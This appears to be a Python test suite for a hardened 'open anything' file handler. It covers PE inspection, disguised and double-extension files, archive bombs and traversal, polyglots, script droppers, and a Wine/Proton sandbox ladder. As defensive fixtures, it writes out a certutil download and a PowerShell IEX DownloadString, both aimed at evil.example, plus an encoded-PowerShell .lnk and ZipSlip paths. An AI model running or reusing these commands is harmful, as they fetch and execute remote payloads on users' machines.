"""Hardened Open-Anything fixture corpus & end-to-end tests (ADR 0039)."""

from __future__ import annotations

import io
import os
import struct
import tarfile
import tempfile
import unittest
import zipfile
from pathlib import Path
from unittest import mock

from sios.opener.detect import detect
from sios.opener.handlers import double_click_open
from sios.opener.ladder import (
    hardened_open,
    inspect_wine_prefix,
    open_with,
    undo_hardened_open,
)
from sios.opener.resolve import Opener
from sios.opener.security import (
    build_sandbox_command,
    inspect_archive_safety,
    scan_file_safety,
)


def _make_pe(
    *,
    arch: int = 0x8664,
    subsystem: int = 2,
    dotnet: bool = False,
    signed_cn: str = "",
    payload: bytes = b"",
) -> bytes:
    """Build a minimal valid synthetic PE32 / PE32+ binary stub."""
    is_64 = arch == 0x8664
    pe_off = 0x80
    buf = bytearray(0x400 + len(payload) + (256 if signed_cn else 0))
    buf[0:2] = b"MZ"
    struct.pack_into("<I", buf, 0x3C, pe_off)
    buf[pe_off:pe_off + 4] = b"PE\x00\x00"
    struct.pack_into("<H", buf, pe_off + 4, arch)
    opt_off = pe_off + 24
    struct.pack_into("<H", buf, opt_off, 0x20B if is_64 else 0x10B)
    struct.pack_into("<H", buf, opt_off + 68, subsystem)
    if dotnet:
        clr_off = opt_off + (224 if is_64 else 208)
        struct.pack_into("<II", buf, clr_off, 0x2000, 0x48)
    if signed_cn:
        cert_rva = 0x380
        cert_blob = f"PKCS7-DUMMY CN={signed_cn} O=Test".encode("ascii")
        cert_dir_off = opt_off + (144 if is_64 else 128)
        struct.pack_into("<II", buf, cert_dir_off, cert_rva, len(cert_blob))
        buf[cert_rva:cert_rva + len(cert_blob)] = cert_blob
    if payload:
        buf[0x280:0x280 + len(payload)] = payload
    return bytes(buf)


class HardenedOpenerCorpusTests(unittest.TestCase):
    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.root = Path(self._tmp.name)
        self._orig_home = os.environ.get("SIOS_HOME")
        os.environ["SIOS_HOME"] = str(self.root / "sios_home")

    def tearDown(self) -> None:
        if self._orig_home is None:
            os.environ.pop("SIOS_HOME", None)
        else:
            os.environ["SIOS_HOME"] = self._orig_home
        self._tmp.cleanup()

    # --- 1. PE inspection (32/64, .NET, NSIS/Inno/MSI/InstallShield, Authenticode) ---
    def test_pe_32_64_dotnet_installers_and_signature(self) -> None:
        pe32 = self.root / "tool32.exe"
        pe32.write_bytes(_make_pe(arch=0x14C, subsystem=3))
        t32 = detect(str(pe32))
        self.assertEqual(t32.kind, "windows_exe")
        self.assertEqual(t32.detail["arch"], "x86")
        self.assertEqual(t32.detail["subsystem"], "console")
        self.assertEqual(t32.detail["signed"], "false")

        pe_dotnet = self.root / "app_net.exe"
        pe_dotnet.write_bytes(_make_pe(arch=0x8664, dotnet=True, signed_cn="Acme Software Ltd"))
        tn = detect(str(pe_dotnet))
        self.assertEqual(tn.detail["arch"], "x86-64")
        self.assertEqual(tn.detail["dotnet"], "true")
        self.assertEqual(tn.detail["signed"], "true")
        self.assertEqual(tn.detail["publisher"], "Acme Software Ltd")

        nsis = self.root / "widget-setup.exe"
        nsis.write_bytes(_make_pe(payload=b"NullsoftInst\x00vcruntime140.dll"))
        self.assertEqual(detect(str(nsis)).detail.get("installer"), "nsis")

        inno = self.root / "editor-setup.exe"
        inno.write_bytes(_make_pe(payload=b"Inno Setup Setup Data (6.2.0)"))
        self.assertEqual(detect(str(inno)).detail.get("installer"), "inno")

        is_exe = self.root / "legacy-setup.exe"
        is_exe.write_bytes(_make_pe(payload=b"InstallShield\x00ISSetupStream"))
        self.assertEqual(detect(str(is_exe)).detail.get("installer"), "installshield")

        msi = self.root / "driver.msi"
        msi.write_bytes(b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 64 + b"Windows Installer")
        self.assertEqual(detect(str(msi)).kind, "windows_msi")
        self.assertEqual(detect(str(msi)).detail.get("installer"), "msi")

    # --- 2. Mislabeled files & double-extension masquerading ---
    def test_mislabeled_pe_as_pdf_and_double_extension_refused(self) -> None:
        fake_pdf = self.root / "invoice.pdf"
        fake_pdf.write_bytes(_make_pe())
        t = detect(str(fake_pdf))
        self.assertEqual(t.kind, "windows_exe")
        self.assertEqual(t.detail.get("mislabeled"), "true")

        res = hardened_open(fake_pdf)
        self.assertTrue(res.refused)
        self.assertFalse(res.ok)
        self.assertEqual(res.strategy, "refused_safety")
        self.assertIn("disguised", res.reply.lower())

        # Also blocked via Opener and double_click_open!
        self.assertEqual(Opener().open(str(fake_pdf)).strategy, "refused_safety")
        self.assertEqual(double_click_open(str(fake_pdf), simulate=True).strategy, "refused_safety")

        dbl = self.root / "report.pdf.exe"
        dbl.write_bytes(_make_pe())
        res_dbl = hardened_open(dbl)
        self.assertTrue(res_dbl.refused)
        self.assertIn("double extension", res_dbl.reply.lower())

    # --- 3. Zip bomb & Path traversal (ZipSlip) & nested archives ---
    def test_zip_bomb_and_path_traversal_refused_without_escape(self) -> None:
        # High-ratio zip bomb (16 MB of zeros compresses to ~16 KB -> >1000x ratio)
        bomb = self.root / "bomb.zip"
        with zipfile.ZipFile(bomb, "w", compression=zipfile.ZIP_DEFLATED) as zf:
            zf.writestr("zeros.bin", b"\x00" * (16 * 1024 * 1024))
        ok_b, reasons_b, _ = inspect_archive_safety(bomb)
        self.assertFalse(ok_b)
        self.assertTrue(any("zip bomb" in r.lower() for r in reasons_b))
        res_b = hardened_open(bomb)
        self.assertTrue(res_b.refused)

        # ZipSlip path traversal
        slip = self.root / "zipslip.zip"
        with zipfile.ZipFile(slip, "w") as zf:
            zf.writestr("../../escaped.txt", "pwned")
        res_s = hardened_open(slip)
        self.assertTrue(res_s.refused)
        self.assertIn("traversal", res_s.reply.lower())
        self.assertFalse((self.root.parent / "escaped.txt").exists())

        # TAR absolute-path traversal
        bad_tar = self.root / "escape.tar"
        with tarfile.open(bad_tar, "w") as tf:
            info = tarfile.TarInfo("/tmp/evil_escape.txt")
            data = b"nope"
            info.size = len(data)
            tf.addfile(info, io.BytesIO(data))
        res_t = hardened_open(bad_tar)
        self.assertTrue(res_t.refused)
        self.assertFalse(Path("/tmp/evil_escape.txt").exists())

        # Safe nested archive (archive-in-archive) is detected and allowed
        inner_buf = io.BytesIO()
        with zipfile.ZipFile(inner_buf, "w") as izf:
            izf.writestr("readme.txt", "hello")
        outer = self.root / "bundle.zip"
        with zipfile.ZipFile(outer, "w") as ozf:
            ozf.writestr("inner.zip", inner_buf.getvalue())
        res_nested = hardened_open(outer)
        self.assertTrue(res_nested.ok)
        self.assertEqual(res_nested.strategy, "safe_archive")
        self.assertIn("inner.zip", res_nested.details["nested_archives"])

    # --- 4. Polyglot file refused ---
    def test_polyglot_png_pe_and_pdf_zip_refused(self) -> None:
        poly = self.root / "vacation.png"
        poly.write_bytes(b"\x89PNG\r\n\x1a\n" + b"\x00" * 32 + _make_pe())
        res = hardened_open(poly)
        self.assertTrue(res.refused)
        self.assertTrue(res.safety.get("is_polyglot"))

        poly_pdf = self.root / "brochure.pdf"
        poly_pdf.write_bytes(b"%PDF-1.7\n" + b"x" * 32 + b"PK\x03\x04dummyzip")
        self.assertTrue(hardened_open(poly_pdf).refused)

    # --- 5. Malicious .lnk / .bat / .ps1 droppers refused; safe script asks ---
    def test_malicious_lnk_and_bat_ps1_refused(self) -> None:
        lnk = self.root / "resume.lnk"
        cmd_utf16 = "powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=".encode("utf-16le")
        lnk.write_bytes(b"\x4c\x00\x00\x00\x01\x14\x02\x00" + b"\x00" * 68 + cmd_utf16)
        self.assertEqual(detect(str(lnk)).kind, "windows_lnk")
        res_lnk = hardened_open(lnk)
        self.assertTrue(res_lnk.refused)
        self.assertIn("encoded_powershell", res_lnk.reply)

        bat = self.root / "update.bat"
        bat.write_text("@echo off\ncertutil.exe -urlcache -f http://evil.example/a.exe a.exe\n")
        self.assertTrue(hardened_open(bat).refused)

        ps1 = self.root / "install.ps1"
        ps1.write_text("IEX (New-Object Net.WebClient).DownloadString('http://evil.example/p.ps1')\n")
        self.assertTrue(hardened_open(ps1).refused)

        # Safe script asks first
        safe_bat = self.root / "hello.bat"
        safe_bat.write_text("@echo off\necho Hello world\n")
        res_safe = hardened_open(safe_bat, confirm=lambda _q: False)
        self.assertTrue(res_safe.needs_confirmation)
        self.assertFalse(res_safe.refused)

    # --- 6. macOS .dmg with .app inside & .app bundle ---
    def test_macos_dmg_and_app_offer_honest_equivalents(self) -> None:
        dmg = self.root / "Photoshop_Installer.dmg"
        dmg.write_bytes(b"\x00" * 128 + b"Photoshop.app" + b"\x00" * 512 + b"koly" + b"\x00" * 508)
        self.assertEqual(detect(str(dmg)).kind, "macos_dmg")
        res = hardened_open(dmg)
        self.assertTrue(res.ok)
        self.assertEqual(res.strategy, "macos_equivalent")
        self.assertIn("cannot run natively on linux", res.reply.lower())
        self.assertTrue(any("gimp" in a.lower() or "photopea" in a.lower() for a in res.alternatives))

        app_dir = self.root / "VLC.app"
        (app_dir / "Contents").mkdir(parents=True)
        (app_dir / "Contents" / "Info.plist").write_text(
            "<plist><dict><key>CFBundleName</key><string>VLC</string></dict></plist>"
        )
        res_app = hardened_open(app_dir)
        self.assertEqual(res_app.strategy, "macos_equivalent")
        self.assertTrue(any("vlc" in a.lower() for a in res_app.alternatives))

    # --- 7. All odd formats + unknown binary blob hexdump ---
    def test_odd_formats_and_unknown_hexdump(self) -> None:
        # ISO-9660 disk image
        iso = self.root / "ubuntu.iso"
        iso_buf = bytearray(0x8010)
        iso_buf[0x8001:0x8006] = b"CD001"
        iso.write_bytes(bytes(iso_buf))
        res_iso = hardened_open(iso)
        self.assertEqual(res_iso.kind, "disk_image")
        self.assertEqual(res_iso.strategy, "mount_ro_or_usb")
        self.assertTrue(any("usb" in a.lower() for a in res_iso.alternatives))

        # EPUB (ZIP with mimetype)
        epub = self.root / "book.epub"
        with zipfile.ZipFile(epub, "w") as zf:
            zf.writestr("mimetype", "application/epub+zip")
        self.assertEqual(detect(str(epub)).kind, "ebook")
        self.assertEqual(hardened_open(epub).strategy, "native_format")

        # Font (OTF), CAD (.blend), Design (.psd), HEIC, RAW (.cr2), ICS, VTT
        samples = [
            ("font.otf", b"OTTO" + b"\x00" * 32, "font"),
            ("model.blend", b"BLENDER-v305" + b"\x00" * 32, "cad_3d"),
            ("art.psd", b"8BPS" + b"\x00" * 32, "design_image"),
            ("photo.heic", b"\x00\x00\x00\x18ftypheic" + b"\x00" * 32, "image"),
            ("raw.cr2", b"II*\x00\x10\x00\x00\x00CR" + b"\x00" * 32, "raw_photo"),
            ("meeting.ics", b"BEGIN:VCALENDAR\nVERSION:2.0\nEND:VCALENDAR\n", "calendar_contact"),
            ("movie.vtt", b"WEBVTT\n\n00:00:01.000 --> 00:00:02.000\nHi\n", "subtitle"),
            ("app.snap", b"hsqs" + b"\x00" * 64, "snap"),
        ]
        for fname, content, expected_kind in samples:
            p = self.root / fname
            p.write_bytes(content)
            self.assertEqual(detect(str(p)).kind, expected_kind, f"Failed for {fname}")

        # .torrent and .apk must ask first!
        tor = self.root / "linux.torrent"
        tor.write_bytes(b"d8:announce25:https://tracker.example/ae")
        self.assertTrue(hardened_open(tor, confirm=lambda _q: False).needs_confirmation)

        apk = self.root / "app.apk"
        with zipfile.ZipFile(apk, "w") as zf:
            zf.writestr("AndroidManifest.xml", "<manifest/>")
        self.assertTrue(hardened_open(apk, confirm=lambda _q: False).needs_confirmation)

        # Unknown binary blob -> hexdump preview + honest explanation
        blob = self.root / "mystery.qzx"
        blob.write_bytes(bytes(range(128, 256)))
        res_unk = hardened_open(blob)
        self.assertEqual(res_unk.strategy, "unknown_hexdump")
        self.assertIn("0000:", res_unk.hexdump)
        self.assertIn("don't recognize", res_unk.reply.lower())

    # --- 8. Program decision ladder, sandboxing, cgroups, fallback, recipe/Ants, manual & undo ---
    def test_program_ladder_sandbox_fallback_undo_and_ants_gating(self) -> None:
        # Native Linux first
        vlc_exe = self.root / "vlc-setup.exe"
        vlc_exe.write_bytes(_make_pe())
        r_nat = hardened_open(vlc_exe)
        self.assertEqual(r_nat.strategy, "native_linux")

        # Web app second
        figma_exe = self.root / "figma-setup.exe"
        figma_exe.write_bytes(_make_pe())
        r_web = hardened_open(figma_exe)
        self.assertEqual(r_web.strategy, "web_app")

        # Proton for games
        game_exe = self.root / "cyberpunk-installer.exe"
        game_exe.write_bytes(_make_pe(payload=b"d3dx9_43.dll"))
        r_game = hardened_open(game_exe, dry_run=True, dxvk_override=True, use_bwrap=True, use_cgroups=True)
        self.assertEqual(r_game.strategy, "proton_game")
        self.assertTrue(r_game.dxvk_enabled)
        self.assertTrue(r_game.sandboxed)
        self.assertTrue(r_game.cgroups_applied)
        self.assertFalse(r_game.network_allowed)  # unsigned -> network blocked by default!
        self.assertIn("--unshare-net", r_game.details["command"])
        self.assertTrue("MemoryMax=2048M" in r_game.details["command"] or ("--memory-mb" in r_game.details["command"] and "2048" in r_game.details["command"]))

        # Power-user Wine prefix inspection
        pref_info = inspect_wine_prefix("cyberpunk")
        self.assertTrue(pref_info["exists"])
        self.assertIn("WINEPREFIX=", pref_info["manual_shell_hint"])

        # Full undo removes the Wine prefix cleanly!
        ok_u, _msg = undo_hardened_open(r_game.undo_id)
        self.assertTrue(ok_u)
        self.assertFalse(Path(r_game.wine_prefix).exists())

        # Crash/timeout fallback: wine fails (124) -> bottles succeeds (0)
        custom_exe = self.root / "custom-cad.exe"
        custom_exe.write_bytes(_make_pe(dotnet=True))
        calls: list[list[str]] = []

        def fake_runner(cmd: list[str], _env: dict[str, str], _t: float) -> tuple[int, str]:
            calls.append(cmd)
            return (124, "Timed out after 45s") if len(calls) == 1 else (0, "OK")

        r_fb = hardened_open(custom_exe, runner=fake_runner, use_bwrap=True, use_cgroups=True)
        self.assertTrue(r_fb.ok)
        self.assertIn(r_fb.strategy, ("bottles_isolated", "wine_fresh_prefix"))
        self.assertEqual(r_fb.tried[0], "wine_sandboxed")
        self.assertIn(r_fb.tried[1], ("bottles_isolated", "wine_fresh_prefix"))
        self.assertIn("dotnet48", r_fb.winetricks_deps)
        self.assertFalse(r_fb.shared_to_ants)  # Ants is off by default!

        # Both fail -> honest VM fallback suggestion
        r_vm = hardened_open(custom_exe, runner=lambda c, e, t: (1, "crash"), use_bwrap=True, use_cgroups=True)
        self.assertFalse(r_vm.ok)
        self.assertEqual(r_vm.strategy, "vm_fallback")
        self.assertEqual(r_vm.tried[0], "wine_sandboxed")
        self.assertIn(r_vm.tried[1], ("bottles_isolated", "wine_fresh_prefix"))
        self.assertEqual(r_vm.tried[2], "vm_fallback")
        self.assertIn("vm", r_vm.reply.lower())

        # Manual "open with..." still works!
        r_man = open_with(custom_exe, "wine", runner=lambda c, e, t: (0, "launched"))
        self.assertTrue(r_man.ok)
        self.assertEqual(r_man.strategy, "manual:wine")


if __name__ == "__main__":
    unittest.main()
